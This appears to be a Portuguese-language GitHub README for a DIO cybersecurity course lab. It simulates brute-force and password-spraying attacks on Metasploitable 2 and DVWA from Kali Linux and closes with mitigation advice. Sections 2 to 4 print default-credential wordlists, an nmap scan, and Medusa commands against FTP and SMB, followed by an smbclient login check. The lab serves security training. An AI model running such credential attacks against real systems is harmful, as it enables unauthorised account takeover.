# Projeto-Dio-AWS-segurança

Simulação prática de ataques de autenticação e força bruta em ambiente controlado utilizando **Kali Linux**, **Metasploitable 2**, **DVWA**, **Nmap** e **Medusa**, juntamente com validação de acessos e recomendações de mitigação para o desafio da [DIO](https://web.dio.me/lab/criando-um-ataque-de-brute-force-de-senhas-com-medusa-e-kali-linux/learning/f43c7f6d-87fa-4f84-9471-a3dc3cc6fac7?back=/track/aws-ciberseguranca).

> ⚠️ **Aviso ético e de laboratório:** execute estes testes **apenas** em máquinas virtuais e redes isoladas de tua propriedade (como rede *Host-Only* ou rede interna no VirtualBox). Nunca realizes testes de intrusão ou enumeração em sistemas ou redes sem autorização formal.

---

## Estrutura do Repositório

```text
Projeto-Dio-AWS-security/
├── README.md
├── wordlists/
│   ├── users.txt
│   └── passwords.txt
├── scripts/
│   └── run_lab_checks.sh
└── images/
    └── (capturas de ecrã dos testes e validações)
```

---

## 1. Arquitetura e Preparação do Ambiente

- **VM de Auditoria:** [Kali Linux](https://www.kali.org/) no VirtualBox
- **VM Alvo Vulnerável:** [Metasploitable 2](https://docs.rapid7.com/metasploit/metasploit-2/) (e aplicação web como o [DVWA](http://www.dvwa.co.uk/) em ambiente de teste)
- **Rede:** Rede interna / *Host-Only* isolada para manter o tráfego restrito ao laboratório

### Descoberta de Serviços com Nmap

Antes de testar autenticações, identifica o IP da VM alvo e verifica as portas e serviços ativos (como FTP na `21`, HTTP na `80` e SMB nas `139`/`445`):

```bash
nmap -p 21,80,139,445 -sV <IP_ALVO>
```

---

## 2. Wordlists Simples para o Laboratório

`wordlists/users.txt`
```text
msfadmin
admin
administrator
root
user
guest
```

`wordlists/passwords.txt`
```text
msfadmin
admin
123456
password
qwerty
1234
```

---

## 3. Cenários de Teste com Medusa

### Cenário A — Força Bruta em FTP (Porta 21)

```bash
medusa -h <IP_ALVO> -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```

### Cenário B — Password Spraying e Enumeração em SMB (Portas 139/445)

Aplica uma ou poucas senhas comuns contra vários utilizadores com número de *threads* moderado (`-t 2`) para evitar sobrecarga ou instabilidade na VM alvo:

```bash
medusa -h <IP_ALVO> -U wordlists/users.txt -p msfadmin -M smb -t 2
```

### Cenário C — Formulário Web (Ex.: DVWA)

Em aplicações web com formulário de login, identifica o endpoint de autenticação, os nomes dos campos de utilizador e palavra-passe e a mensagem indicadora de falha ou sucesso, ajustando a taxa de pedidos para evitar respostas inconsistentes ou bloqueios.

---

## 4. Validação de Acesso e Limitações

Para confirmar o acesso legítimo a partilhas SMB após encontrar uma credencial válida:

```bash
smbclient -L //<IP_ALVO>/ -U <USUARIO>%<SENHA>
```

### Pontos de Atenção
- **Número de *threads* (`-t`):** valores muito altos em VMs locais podem gerar *timeouts*, perda de pacotes ou falsos-positivos.
- **Limitações em sistemas modernos:** aplicações web atuais costumam incluir tokens CSRF, CAPTCHA, *rate limiting*, bloqueio temporário de conta e MFA, reduzindo a eficácia de tentativas diretas sem autenticação forte.

---

## 5. Medidas de Mitigação e Prevenção

1. **Palavras-passe fortes e remoção de credenciais padrão:** eliminar palavras-passe triviais ou de fábrica em serviços e sistemas.
2. **Autenticação multifator (MFA):** adiciona uma camada extra de verificação mesmo que uma palavra-passe seja adivinhada ou comprometida.
3. **Bloqueio de conta e *rate limiting*:** limitar tentativas falhadas consecutivas por conta e por endereço IP de origem.
4. **Exposição mínima de serviços:** restringir acessos a SMB e FTP apenas às redes internas necessárias e privilegiar protocolos seguros (como SFTP em vez de FTP em texto claro).
5. **Monitorização e alertas:** analisar registos de autenticação falhada (`vsftpd`, `smbd`, eventos de segurança do sistema ou alertas de IDS/SIEM).

---

## 6. Referências

- [Documentação do Medusa](http://www.foofus.net/jmk/medusa/medusa.html)
- [Manual Oficial do Nmap](https://nmap.org/book/)
- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Metasploitable 2 – Rapid7 Documentation](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Documentação do GitHub](https://docs.github.com/)
- [GitHub Markdown](https://docs.github.com/pt/get-started/writing-on-github/getting-started-with-writing-and-formatting-on-github/basic-writing-and-formatting-syntax)
